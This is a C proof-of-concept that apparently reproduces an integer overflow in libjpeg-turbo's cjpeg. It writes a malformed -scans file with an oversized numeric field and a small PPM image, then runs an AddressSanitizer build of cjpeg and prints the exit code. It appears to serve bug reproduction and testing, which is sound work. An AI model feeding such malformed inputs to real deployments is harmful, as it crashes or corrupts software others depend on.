#include <stdio.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef BUILD_DIR
#define BUILD_DIR "/workspace/libjpeg-turbo-2.0.90/build-asan"
#endif

int main(void) {
    const char *scan_path = "/tmp/a6_ovf.scan";
    const char *ppm_path = "/tmp/a6_rgb16x8.ppm";

    FILE *fs = fopen(scan_path, "wb");
    if (!fs) return 1;
    fprintf(fs, "99999999999999999999: 0 63 0 0;\n");
    fclose(fs);

    FILE *fp = fopen(ppm_path, "wb");
    if (!fp) return 1;
    fprintf(fp, "P6\n16 8\n255\n");
    for (int i = 0; i < 16 * 8; i++) {
        unsigned char px[3] = { 120, 130, 140 };
        fwrite(px, 1, 3, fp);
    }
    fclose(fp);

    char bin[512];
    snprintf(bin, sizeof(bin), "%s/cjpeg-static", BUILD_DIR);
    if (access(bin, X_OK) != 0) snprintf(bin, sizeof(bin), "%s/cjpeg", BUILD_DIR);

    pid_t pid = fork();
    if (pid == 0) {
        char *const args[] = { bin, "-scans", (char *)scan_path, "-outfile", "/dev/null", (char *)ppm_path, NULL };
        execv(bin, args);
        _exit(127);
    }
    int status = 0;
    waitpid(pid, &status, 0);
    int rc = WIFEXITED(status) ? WEXITSTATUS(status) : 128 + WTERMSIG(status);
    printf("A6 cjpeg -scans overflow exit=%d\n", rc);
    return rc;
}
